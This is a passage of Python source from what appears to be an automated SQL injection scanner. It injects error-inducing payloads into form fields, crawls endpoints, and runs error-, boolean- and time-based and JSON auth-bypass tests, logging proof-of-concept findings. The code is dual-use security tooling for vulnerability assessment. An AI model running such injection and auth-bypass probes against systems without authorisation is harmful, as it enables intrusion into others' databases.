            for field in form["testable_fields"]:
                for payload in ERROR_PAYLOADS[:5]:  # Use fewer payloads for forms to reduce noise
                    form_data = base_data.copy()
                    form_data[field] = form_data.get(field, "") + payload
                    try:
                        if method == "POST":
                            resp = self.session.post(action, data=form_data, timeout=self.req_timeout, verify=False)
                        else:
                            resp = self.session.get(action, params=form_data, timeout=self.req_timeout, verify=False)
                        db_type = self._detect_sql_error(resp.text)
                        if db_type and db_type == baseline_db_type:
                            continue
                        if db_type:
                            finding = {
                                "type": "error_based_post" if method == "POST" else "error_based_form_get",
                                "field": field,
                                "payload": payload,
                                "db_engine": db_type,
                                "url": action,
                                "method": method,
                            }
                            findings.append(finding)

                            req_data = {
                                "url": action,
                                "method": method,
                                "headers": {"Content-Type": "application/x-www-form-urlencoded"} if method == "POST" else {},
                                "data": form_data,
                            }
                            self.log_poc_event(
                                "SQL_Injection", req_data,
                                f"Error-based SQLi in {method} form field '{field}' at {action} — {db_type} error detected",
                                severity="Critical"
                            )
                            break
                    except requests.RequestException:
                        continue
        return findings

    def run(self):
        print(f"    [SQLi Scanner] Starting SQL injection tests on {self.target}...")
        
        all_findings = {
            "error_based": [],
            "boolean_based": [],
            "time_based": [],
            "post_forms": [],
            "boolean_based_forms": [],
            "json_body_injection": [],
            "json_auth_bypass": [],
            "summary": "",
        }

        # Collect all target URLs to scan
        urls_to_scan = [self.target]
        parsed_target = urlparse(self.target)
        if "test_id" not in parsed_target.query:
            sep = "&" if parsed_target.query else "?"
            urls_to_scan.append(self.target + sep + "test_id=1")

        # url -> {"method", "example", "string_fields"} for schema-discovered
        # JSON-RPC POST/PUT/PATCH bodies (see _test_json_body_injection).
        json_body_targets = {}

        crawled_list = self.config.get("crawled_pages_list", [])
        for page in crawled_list:
            if isinstance(page, dict):
                url = page.get("url")
                if url and url not in urls_to_scan:
                    urls_to_scan.append(url)
                if url and page.get("json_body_example") and page.get("json_body_string_fields"):
                    json_body_targets[url] = {
                        "method": page.get("json_body_method", "POST"),
                        "example": page["json_body_example"],
                        "string_fields": page["json_body_string_fields"],
                    }

        print(f"    [SQLi Scanner] Derived {len(urls_to_scan)} endpoint(s) for SQLi testing.")
        
        for url in urls_to_scan:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            # Measure baseline latency AND capture baseline response body dynamically
            # for this URL — the latency anchors time-based detection, the body
            # anchors boolean-based detection (see _test_boolean_based docstring).
            start_baseline = time.time()
            try:
                baseline_resp = self.session.get(url, timeout=self.req_timeout, verify=False)
                baseline_elapsed = time.time() - start_baseline
                baseline_len = len(baseline_resp.text)
                baseline_text = baseline_resp.text
            except Exception:
                baseline_elapsed = 0.5  # fallback
                baseline_len = 0
                baseline_text = ""

            if params:
                print(f"    [SQLi Scanner] Testing parameters on: {url} (Baseline Latency: {round(baseline_elapsed, 2)}s)")
                all_findings["error_based"].extend(self._test_error_based(url, params, baseline_text=baseline_text))
                all_findings["boolean_based"].extend(self._test_boolean_based(url, params, baseline_len=baseline_len))
                all_findings["time_based"].extend(self._test_time_based(url, params, baseline_elapsed=baseline_elapsed))
            
            # Always test POST forms on each endpoint
            all_findings["post_forms"].extend(self._test_post_forms(url))
            all_findings["boolean_based_forms"].extend(self._test_boolean_based_forms(url))

            json_target = json_body_targets.get(url)
            if json_target:
                all_findings["json_body_injection"].extend(self._test_json_body_injection(
                    url, json_target["method"], json_target["example"], json_target["string_fields"]
                ))

            # Auth-bypass on JSON login endpoints (incl. JS-discovered SPA
            # endpoints with no URL/form param for the checks above to target).
            all_findings["json_auth_bypass"].extend(self._test_json_auth_bypass(url))

        if json_body_targets:
            print(f"    [SQLi Scanner] Tested {len(json_body_targets)} schema-discovered JSON request "
                  f"body endpoint(s) (OpenAPI-derived, not URL/form params).")

        total = (len(all_findings["error_based"]) + len(all_findings["boolean_based"]) +
                 len(all_findings["time_based"]) + len(all_findings["post_forms"]) +
                 len(all_findings["boolean_based_forms"]) + len(all_findings["json_body_injection"]) +
                 len(all_findings["json_auth_bypass"]))

        if total > 0:
            all_findings["summary"] = f"Found {total} potential SQL injection vulnerabilities"
            all_findings["vulnerable"] = True
        else:
            all_findings["summary"] = "No SQL injection vulnerabilities detected"
            all_findings["vulnerable"] = False

        self.session.close()
        self.results = all_findings
        return self.results
